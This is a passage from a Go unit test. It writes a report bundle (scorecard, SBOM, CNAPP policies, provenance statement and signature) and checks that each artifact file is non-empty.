			CNAPPPoliciesYAML:   cnappYAML,
			ProvenanceStatement: stmtBytes,
			ProvenanceSignature: sigBytes,
		})
		if err != nil {
			t.Fatalf("WriteReportBundleWithArtifacts: %v", err)
		}
		for _, p := range []string{paths.ScorecardPath, paths.SBOMPath, paths.CNAPPPath, paths.ProvenancePath, paths.SignaturePath} {
			if data, rErr := os.ReadFile(p); rErr != nil || len(data) == 0 {
				t.Fatalf("expected non-empty artifact %s (err=%v)", p, rErr)
			}
		}
	})
}
